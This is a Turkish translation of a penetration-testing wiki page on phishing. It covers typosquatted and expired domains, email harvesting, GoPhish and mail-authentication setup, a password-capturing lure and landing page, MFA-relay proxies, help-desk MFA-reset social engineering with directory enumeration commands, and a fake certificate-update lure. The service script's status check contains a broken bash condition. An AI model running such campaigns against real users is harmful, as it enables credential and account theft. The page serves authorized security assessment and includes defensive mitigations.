# <span class="translation-source-anchor" id="phishing-methodology"></span>Oltalama Metodolojisi

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodoloji

1. Kurban hakkında keşif yapma
   1. **kurbanın etki alanını** seçin.
   2. Kurbanın kullandığı **oturum açma portallarını arayarak** temel bir web keşfi yapın ve hangisini **taklit** edeceğinize **karar verin**.
   3. **OSINT** kullanarak **e-posta adreslerini bulun**.
2. Ortamı hazırlayın
   1. Oltalama değerlendirmesinde kullanacağınız **etki alanını satın alın**
   2. **E-posta hizmetiyle** ilgili kayıtları yapılandırın (SPF, DMARC, DKIM, rDNS)
   3. VPS'yi **gophish** ile yapılandırın
3. Kampanyayı hazırlayın
   1. **e-posta şablonunu** hazırlayın
   2. Kimlik bilgilerini çalmak için **web sayfasını** hazırlayın
4. Kampanyayı başlatın!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Benzer etki alanı adları oluşturun veya güvenilir bir etki alanı satın alın

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Etki Alanı Adı Değiştirme Teknikleri

- **Anahtar kelime**: Etki alanı adı, orijinal etki alanının önemli bir **anahtar kelimesini** **içerir** (ör. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **tireli alt etki alanı**: Bir alt etki alanındaki **noktayı tireyle değiştirin** (ör. www-zelster.com).
- **Yeni TLD**: **Yeni bir TLD** kullanan aynı etki alanı (ör. zelster.org)
- **Homoglif**: Etki alanı adındaki bir harfi **benzer görünen harflerle** **değiştirir** (ör. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Harflerin yerini değiştirme:** Etki alanı adındaki **iki harfin yerini değiştirir** (ör. zelsetr.com).
- **Tekilleştirme/Çoğullaştırma**: Etki alanı adının sonuna “s” ekler veya buradan “s” harfini kaldırır (ör. zeltsers.com).
- **Harf çıkarma**: Etki alanı adındaki harflerden **birini kaldırır** (ör. zelser.com).
- **Harf yineleme:** Etki alanı adındaki harflerden **birini tekrarlar** (ör. zeltsser.com).
- **Değiştirme**: Homoglif yöntemine benzer, ancak daha az gizlidir. Alan adındaki harflerden birini, örneğin klavyede özgün harfin yakınındaki bir harfle değiştirir (örn. zektser.com).
- **Alt alan adı oluşturma**: Alan adının içine bir **nokta** ekleyin (örn. ze.lster.com).
- **Ekleme**: Alan adına bir **harf ekler** (örn. zerltser.com).
- **Nokta eksikliği**: Üst düzey alan adını alan adına ekleyin (örn. zelstercom.com).

**Otomatik araçlar**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Web siteleri**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Bit çevirme

Güneş patlamaları, kozmik ışınlar veya donanım hataları gibi çeşitli etkenler nedeniyle depolanan ya da iletişim hâlindeki bazı bitlerin otomatik olarak tersine dönmesi **mümkündür** .

Bu kavram **DNS isteklerine uygulandığında**, **DNS sunucusunun aldığı alan adının** başlangıçta istenen alan adıyla aynı olmaması mümkündür.

Örneğin, "windows.com" alan adındaki tek bir bitin değişmesi, alan adını "windnws.com" olarak değiştirebilir.

Saldırganlar, kurbanın alan adına benzeyen birden fazla bit çevirme alan adı kaydederek **bundan yararlanabilir** . Amaçları, yasal kullanıcıları kendi altyapılarına yönlendirmektir.

Daha fazla bilgi için [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/) sayfasını okuyun.<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Güvenilir bir alan adı satın alın

Kullanabileceğiniz süresi dolmuş bir alan adını [https://www.expireddomains.net/](https://www.expireddomains.net) üzerinde arayabilirsiniz.\
Satın alacağınız süresi dolmuş alan adının **zaten iyi bir SEO değerine sahip olduğundan** emin olmak için şu platformlarda nasıl sınıflandırıldığını arayabilirsiniz:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>E-posta adreslerini bulma

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (%100 ücretsiz)
- [https://phonebook.cz/](https://phonebook.cz) (%100 ücretsiz)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Daha fazla geçerli e-posta adresi **bulmak** veya daha önce bulduklarınızı **doğrulamak** için, kurbanın SMTP sunucularında kaba kuvvet saldırısı uygulayıp uygulayamayacağınızı kontrol edebilirsiniz. [E-posta adreslerini doğrulamayı/bulmayı burada öğrenin](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Ayrıca, kullanıcıların e-postalarına erişmek için **herhangi bir web portalı kullanmaları** durumunda, portalın **kullanıcı adı kaba kuvvet saldırılarına** karşı savunmasız olup olmadığını kontrol etmeyi ve mümkünse bu açıktan yararlanmayı unutmayın.

## <span class="translation-source-anchor" id="configuring-gophish"></span>GoPhish'i yapılandırma

### <span class="translation-source-anchor" id="installation"></span>Kurulum

Buradan indirebilirsiniz: [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

İndirin ve `/opt/gophish` dizinine açın, ardından `/opt/gophish/gophish`\
 dosyasını çalıştırın. Çıktıda, 3333 numaralı bağlantı noktasındaki yönetici kullanıcısı için bir parola verilecektir. Bu nedenle, o bağlantı noktasına erişin ve yönetici parolasını değiştirmek için bu kimlik bilgilerini kullanın. Bu bağlantı noktasını yerel makineye tünellemeniz gerekebilir:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Yapılandırma

**TLS sertifikası yapılandırması**

Bu adımdan önce, kullanacağınız **alan adını zaten satın almış** olmanız ve alan adının, **gophish**'i yapılandırdığınız VPS'nin **IP adresine** **yönleniyor** olması gerekir.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**E-posta yapılandırması**

Kurulumu başlatın: `apt-get install postfix`

Ardından alan adını aşağıdaki dosyalara ekleyin:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Ayrıca `/etc/postfix/main.cf` dosyasındaki şu değişkenleri değiştirin:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Son olarak, **`/etc/hostname`** ve **`/etc/mailname`** dosyalarını alan adınızla değiştirin ve **VPS'nizi yeniden başlatın.**

Şimdi, VPS'nin **IP adresine** yönlenen bir **DNS A kaydı** oluşturun: `mail.<domain>` ve `mail.<domain>` adresine yönlenen bir **DNS MX** kaydı oluşturun.

Şimdi bir e-posta göndermeyi deneyelim:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Gophish yapılandırması**

Gophish'i durdurun ve yapılandırmaya başlayalım.\
`/opt/gophish/config.json` dosyasını aşağıdaki gibi değiştirin (https kullanımına dikkat edin):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Gophish hizmetini yapılandırma**

Gophish hizmetini oluşturup otomatik başlatılmasını ve hizmet olarak yönetilmesini sağlamak için, aşağıdaki içeriğe sahip `/etc/init.d/gophish` dosyasını oluşturabilirsiniz:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Hizmeti yapılandırmayı tamamlayın ve şu komutla denetleyin:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Posta sunucusunu ve alan adını yapılandırma

### <span class="translation-source-anchor" id="wait--be-legit"></span>Bekleyin ve meşru görünün

Alan adı ne kadar eskiyse spam olarak işaretlenme olasılığı o kadar düşüktür. Bu nedenle, kimlik avı değerlendirmesinden önce mümkün olduğunca uzun süre (en az 1 hafta) beklemelisiniz. Ayrıca, itibarlı bir sektöre ait bir sayfa koyarsanız elde edilen itibar daha iyi olur.

Bir hafta beklemeniz gerekse bile her şeyi şimdi yapılandırmayı tamamlayabileceğinizi unutmayın.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Ters DNS (rDNS) kaydını yapılandırma

VPS'nin IP adresini alan adına çözümleyen bir rDNS (PTR) kaydı ayarlayın.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Gönderen İlkesi Çerçevesi (SPF) Kaydı

Yeni alan adı için bir SPF kaydı **yapılandırmalısınız**. SPF kaydının ne olduğunu bilmiyorsanız [**bu sayfayı okuyun**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

SPF politikanızı oluşturmak için [https://www.spfwizard.net/](https://www.spfwizard.net) kullanabilirsiniz (VPS makinesinin IP adresini kullanın)

![Kimlik avı alan adı için SPF kaydı oluşturmaya yönelik SPF Sihirbazı formu](<../../images/image (1037).png>)

Bir TXT kaydında alan adı içine girilmesi gereken içerik:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Etki Alanı Tabanlı İleti Kimlik Doğrulama, Raporlama ve Uyumluluk (DMARC) Kaydı

Yeni alan adı için bir DMARC kaydı **yapılandırmalısınız**. DMARC kaydının ne olduğunu bilmiyorsanız [**bu sayfayı okuyun**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Aşağıdaki içeriğe sahip, `_dmarc.<domain>` ana bilgisayar adını gösteren yeni bir DNS TXT kaydı oluşturmanız gerekir:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>DomainKeys Tanımlı Posta (DKIM)

Yeni alan adı için bir DKIM **yapılandırmalısınız**. DKIM kaydının ne olduğunu bilmiyorsanız [**bu sayfayı okuyun**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Bu eğitim şu kaynağa dayanmaktadır: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> DKIM anahtarının oluşturduğu iki B64 değerini birleştirmeniz gerekir:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>E-posta yapılandırma puanınızı test edin

Bunu [https://www.mail-tester.com/](https://www.mail-tester.com) kullanarak yapabilirsiniz.\
Sayfaya gidip size verilen adrese bir e-posta göndermeniz yeterli:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

E-posta yapılandırmanızı **kontrol etmek** için `check-auth@verifier.port25.com` adresine e-posta gönderip **yanıtı okuyabilirsiniz** (bunun için **açmanız** gereken bağlantı noktası **25** 'tir ve e-postayı root kullanıcısı olarak gönderirseniz yanıtı _/var/mail/root_ dosyasında görebilirsiniz e-postayı root kullanıcısı olarak gönderirseniz).\
Tüm testleri geçtiğinizi kontrol edin:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Ayrıca, kontrolünüzdeki bir Gmail hesabına **ileti gönderebilir** ve Gmail gelen kutunuzdaki **e-postanın başlıklarını** kontrol edebilirsiniz; `dkim=pass`, `Authentication-Results` başlık alanında bulunmalıdır.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>Spamhouse Kara Listesinden Çıkarılma

[www.mail-tester.com](https://www.mail-tester.com) sayfası, alan adınızın Spamhouse tarafından engellenip engellenmediğini gösterebilir. Alan adınızın/IP adresinizin listeden çıkarılmasını şu adresten isteyebilirsiniz: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Microsoft Kara Listesinden Çıkarılma

​​Alan adınızın/IP adresinizin listeden çıkarılmasını [https://sender.office.com/](https://sender.office.com) adresinden isteyebilirsiniz.

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>GoPhish Kampanyası Oluşturma ve Başlatma

### <span class="translation-source-anchor" id="sending-profile"></span>Gönderim Profili

- Gönderen profilini tanımlamak için bir **ad belirleyin**
- Kimlik avı e-postalarını hangi hesaptan göndereceğinize karar verin. Öneriler: _noreply, support, servicedesk, salesforce..._
- Kullanıcı adını ve parolayı boş bırakabilirsiniz; ancak Sertifika Hatalarını Yoksay seçeneğini işaretlediğinizden emin olun.

![GoPhish Kampanyası Oluşturma ve Başlatma - Gönderim Profili: Kullanıcı adını ve parolayı boş bırakabilirsiniz; ancak Sertifika Hatalarını Yoksay seçeneğini işaretlediğinizden emin olun](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Her şeyin çalıştığını test etmek için "**Test E-postası Gönder**" işlevini kullanmanız önerilir.\
> Test yaparken kara listeye alınmamak için test e-postalarını **10 dakikalık e-posta adreslerine göndermenizi** öneririm.

### <span class="translation-source-anchor" id="email-template"></span>E-posta Şablonu

- Şablonu tanımlamak için bir **ad belirleyin**
- Ardından bir **konu** yazın (olağandışı bir şey olmasın; normal bir e-postada görmeyi bekleyebileceğiniz bir şey olsun)
- "**İzleme Görseli Ekle**" seçeneğini işaretlediğinizden emin olun
- **E-posta şablonunu** yazın (aşağıdaki örnekte olduğu gibi değişkenler kullanabilirsiniz):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

E-postanın **inandırıcılığını artırmak için** müşteriden gelen bir e-postadaki imzayı kullanmanız önerilir. Öneriler:

- **Var olmayan bir adrese** e-posta gönderin ve yanıtın bir imza içerip içermediğini kontrol edin.
- info@ex.com, press@ex.com veya public@ex.com gibi **genel e-posta adreslerini** bulun, bu adreslere e-posta gönderin ve yanıtı bekleyin.
- **Bulduğunuz geçerli e-posta adreslerinden** biriyle iletişime geçmeyi deneyin ve yanıtı bekleyin

![Gönderim Profili - E-posta Şablonu: Bulduğunuz geçerli e-posta adreslerinden biriyle iletişime geçmeyi deneyin ve yanıtı bekleyin](<../../images/image (80).png>)

> [!TIP]
> E-posta Şablonu, **gönderilecek dosyalar eklemenize** de olanak tanır. Özel olarak hazırlanmış dosyalar/belgeler kullanarak NTLM sorgulamalarını da ele geçirmek istiyorsanız [bu sayfayı okuyun](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Açılış Sayfası

- Bir **ad** yazın
- Web sayfasının **HTML kodunu yazın** . Web sayfalarını **içe aktarabileceğinizi** unutmayın.
- **Gönderilen Verileri Yakala** ve **Parolaları Yakala** seçeneklerini işaretleyin
- Bir **yönlendirme** ayarlayın

![E-posta Şablonu - Açılış Sayfası: Gönderilen Verileri Yakala ve Parolaları Yakala seçeneklerini işaretleyin](<../../images/image (826).png>)

> [!TIP]
> Genellikle sayfanın HTML kodunu değiştirmeniz ve **sonuçtan memnun kalana kadar** yerel ortamda (belki bir Apache sunucusu kullanarak) birkaç test yapmanız gerekir. Ardından bu HTML kodunu kutuya yazın.\
> HTML için **bazı statik kaynakları** (örneğin CSS ve JS sayfaları) kullanmanız gerekiyorsa, bunları _**/opt/gophish/static/endpoint**_ konumuna kaydedebilirsiniz ve ardından _**/static/\<filename>**_ yolundan erişebilirsiniz

> [!TIP]
> Yönlendirme için kullanıcıları kurbanın **gerçek ana web sayfasına yönlendirebilir** veya örneğin _/static/migration.html_ sayfasına yönlendirebilirsiniz; bir **yükleniyor simgesi (**[**https://loading.io/**](https://loading.io)**) ekleyip 5 saniye bekledikten sonra işlemin başarılı olduğunu belirtebilirsiniz**.

### <span class="translation-source-anchor" id="users--groups"></span>Kullanıcılar ve Gruplar

- Bir ad belirleyin
- **Verileri içe aktarın** (örnekteki şablonu kullanabilmek için her kullanıcının adını, soyadını ve e-posta adresini bilmeniz gerektiğini unutmayın)

![Açılış Sayfası - Kullanıcılar ve Gruplar: Verileri içe aktarın (örnekteki şablonu kullanabilmek için her kullanıcının adını, soyadını ve e-posta adresini bilmeniz gerektiğini unutmayın)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Kampanya

Son olarak bir ad, e-posta şablonu, açılış sayfası, URL, gönderim profili ve grup seçerek bir kampanya oluşturun. URL'nin kurbanlara gönderilecek bağlantı olacağını unutmayın.

**Gönderim Profilinin, son kimlik avı e-postasının nasıl göründüğünü görmek için bir test e-postası göndermenizi sağladığını unutmayın**:

![Kullanıcılar ve Gruplar - Kampanya: Gönderim Profilinin, son kimlik avı e-postasının nasıl göründüğünü görmek için bir test e-postası göndermenizi sağladığını unutmayın](<../../images/image (192).png>)

Her şey hazır olduğunda kampanyayı başlatmanız yeterli!

## <span class="translation-source-anchor" id="website-cloning"></span>Web Sitesi Klonlama

Herhangi bir nedenle web sitesini klonlamak istiyorsanız şu sayfaya göz atın:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Ele geçirilmiş bir sitede C2 denetimli sertifika onarımı tuzağı

Meşru bir siteye enjekte edilen JavaScript, sulama deliği tuzağını Windows ziyaretçileriyle ve hedef ana makineyle sınırlandırabilir, ardından sayfayı değiştirmeden önce bir operatör uç noktasını yoklayabilir. Gözlemlenen akışlardan birinde, `GET /image-check?t=<datetime>` sunucunun ziyaretçileri IP ve coğrafi konuma göre seçmesini sağladı: **HTTP 200 gerçek sayfayı korudu**, yanıt alınamaması ise yerelleştirilmiş sahte bir Chrome sertifika uyarısının sayfanın yerini almasına neden oldu. Bu, tarayıcı kaynaklı bir TLS hatası değil, istemci tarafında sayfa değişimidir; C2'ye ulaşılamayan dal tuzak sayfasını gösterir, dolayısıyla denetimin başarısız olması sayfanın olduğu gibi kalmasına yol açmaz.<sup>[[16]](#references)</sup>

Uyarıdaki **Sertifika yükle** düğmesi, `POST /report-url` isteğini `window.location.href` içeren JSON ile gönderdi ve bir MSI indirmesi başlattı. Yükleyicinin çalıştırılması yine de kullanıcıya bağlıydı. Çalıştırıldıktan sonra arka kapı `/register-ip` isteğini gönderdi; sunucu daha sonraki ziyaretlerde bu ana makineye normal sayfa yanıtını döndürebilirdi. Bu üç istek; ziyaretçi seçimini, tıklamayı ve çalıştırmayı birbirinden ayırır; tek başına indirme, yükleyicinin çalıştırıldığını kanıtlamaz.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Arka Kapı İçeren Belgeler ve Dosyalar

Bazı kimlik avı değerlendirmelerinde (özellikle Red Team çalışmalarında) **bir tür arka kapı içeren dosyalar da göndermek** isteyebilirsiniz (belki bir C2 ya da yalnızca kimlik doğrulamayı tetikleyecek bir şey).\
Bazı örnekler için şu sayfaya göz atın:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>MFA Kimlik Avı

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Proxy MitM aracılığıyla

Önceki saldırı oldukça zekicedir; gerçek bir web sitesini taklit eder ve kullanıcının girdiği bilgileri toplarsınız. Ne yazık ki kullanıcı doğru parolayı girmediyse veya taklit ettiğiniz uygulamada 2FA yapılandırılmışsa, **bu bilgiler kandırılan kullanıcıyı taklit etmenizi sağlamaz**.

[**evilginx2**](https://github.com/kgretzky/evilginx2) gibi araçlar burada işe yarar: [**CredSniper**](https://github.com/ustayready/CredSniper) ve [**muraena**](https://github.com/muraenateam/muraena). Bu araç, MitM benzeri bir saldırı gerçekleştirmenizi sağlar. Temel olarak saldırı şu şekilde işler:

1. Gerçek web sayfasının giriş formunu **taklit edersiniz** .
2. Kullanıcı **kimlik bilgilerini** sahte sayfanıza **gönderir** ve araç bunları gerçek web sayfasına ileterek kimlik bilgilerinin işe yarayıp yaramadığını **kontrol eder**.
3. Hesapta **2FA** yapılandırılmışsa MitM sayfası bunu ister ve **kullanıcı girdiğinde** araç gerçek web sayfasına gönderir.
4. Kullanıcı kimlik doğrulamasını tamamladığında, saldırgan olarak MitM işlemi sırasında gerçekleşen tüm etkileşimlerde **kimlik bilgilerini, 2FA'yı, çerezi ve tüm bilgileri yakalamış** olursunuz.

### <span class="translation-source-anchor" id="via-vnc"></span>VNC aracılığıyla

Ya kurbanı orijinal sayfayla aynı görünen **kötü amaçlı bir sayfaya göndermek** yerine, onu gerçek web sayfasına bağlı bir tarayıcı içeren **VNC oturumuna** gönderseydiniz? Ne yaptığını görebilir, parolasını, kullandığı MFA'yı, çerezlerini çalabilirsiniz...\
Bunu [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC) ile yapabilirsiniz.<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Tespit edileni tespit etmek

Elbette, ifşa olup olmadığınızı öğrenmenin en iyi yollarından biri **alan adınızı kara listelerde aramaktır**. Listede görünüyorsa, bir şekilde alan adınız şüpheli olarak tespit edilmiştir.\
Alan adınızın herhangi bir kara listede yer alıp almadığını kontrol etmenin kolay bir yolu, [https://malwareworld.com/](https://malwareworld.com) kullanmaktır.

Ancak, aşağıda açıklandığı gibi, kurbanın **aktif olarak gerçek dünyadaki şüpheli kimlik avı faaliyetlerini arayıp aramadığını** anlamanın başka yolları da vardır:


{{#ref}}
detecting-phising.md
{{#endref}}

Kurbanın alan adına **çok benzeyen bir alan adı satın alabilir** **ve/veya kendi kontrolünüzdeki bir alan adının** **alt alan adı** için **kurbanın alan adındaki** **anahtar kelimeyi içeren** bir sertifika oluşturabilirsiniz. **Kurban** bunlarla herhangi bir **DNS veya HTTP etkileşimi** kurarsa, **şüpheli alan adlarını aktif olarak araştırdığını** anlarsınız ve çok gizli hareket etmeniz gerekir.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Kimlik avını değerlendirme

E-postanızın spam klasörüne düşüp düşmeyeceğini ya da engellenip engellenmeyeceğini veya başarılı olup olmayacağını değerlendirmek için [**Phishious** ](https://github.com/Rices/Phishious)kullanın.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Yoğun Destekli Kimlik İhlali (Yardım Masası MFA Sıfırlaması)

Modern saldırı grupları, MFA'yı aşmak için e-posta tuzaklarını giderek daha sık atlayıp **doğrudan hizmet masası / kimlik kurtarma sürecini hedef alıyor** .  Saldırı tamamen "mevcut araçlardan yararlanma" esasına dayanır: saldırgan geçerli kimlik bilgilerini ele geçirdikten sonra yerleşik yönetici araçlarıyla ilerler; kötü amaçlı yazılım gerekmez.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Saldırı akışı
1. Kurban hakkında keşif yapma 
   * LinkedIn, veri sızıntıları, herkese açık GitHub vb. kaynaklardan kişisel ve kurumsal bilgileri toplama.  
   * Yüksek değerli kimlikleri (yöneticiler, BT, finans) belirleyin ve parola / MFA sıfırlama için **tam yardım masası sürecini** ortaya çıkarın.
2. Gerçek zamanlı sosyal mühendislik  
   * Hedefin kimliğine bürünerek yardım masasına telefon edin, Teams'ten veya sohbet üzerinden ulaşın (çoğunlukla **sahte arayan kimliği** ya da **klonlanmış ses** kullanarak).  
   * Bilgiye dayalı doğrulamayı geçmek için önceden toplanmış kişisel olarak tanımlanabilir bilgileri (PII) verin.  
   * Görevliyi **MFA gizli bilgisini sıfırlamaya** veya kayıtlı bir mobil numarada **SIM takası** yapmaya ikna edin.
3. Erişim sonrası hemen gerçekleştirilen eylemler (gerçek vakalarda ≤60 dakika)  
   * Herhangi bir web SSO portalı üzerinden bir dayanak noktası oluşturun.  
   * Yerleşik araçları kullanarak AD / AzureAD'yi numaralandırın (ikili dosya bırakmadan):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Ortamda zaten izin verilen **WMI**, **PsExec** veya meşru **RMM** aracılarıyla yanal hareket.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Tespit ve Azaltma
* Yardım masası üzerinden kimlik kurtarma işlemini **ayrıcalıklı bir işlem** olarak ele alın; ek kimlik doğrulaması ve yönetici onayı isteyin.
* Şu durumlarda uyarı veren **Kimlik Tehditlerini Algılama ve Müdahale (ITDR)** / **UEBA** kuralları dağıtın:  
  * MFA yöntemi değiştiğinde ve yeni bir cihazdan / coğrafi konumdan kimlik doğrulaması yapıldığında.  
  * Aynı hesabın hemen ardından ayrıcalık yükseltmesi (kullanıcı-→-yönetici).  
* Yardım masası aramalarını kaydedin ve herhangi bir sıfırlama işleminden önce **önceden kayıtlı bir numarayı geri arayarak doğrulama** şartı koyun.
* Yeni sıfırlanan hesapların yüksek ayrıcalıklı belirteçleri otomatik olarak **devralmaması** için **JIT (Just-In-Time) / Ayrıcalıklı Erişim** uygulayın.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Ölçekli Aldatma – SEO Zehirlemesi ve “ClickFix” Kampanyaları
Suç grupları, **arama motorlarını ve reklam ağlarını dağıtım kanalına dönüştüren** kitlesel saldırılarla yüksek temaslı operasyonların maliyetini dengeler.<sup>[[6]](#references)</sup>

1. **SEO zehirlemesi / kötü amaçlı reklamcılık** , `chromium-update[.]site` gibi sahte bir sonucu en üstteki arama reklamlarına taşır.
2. Kurban küçük bir **ilk aşama yükleyicisi** indirir (genellikle JS/HTA/ISO). Unit 42'nin gözlemlediği örnekler:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
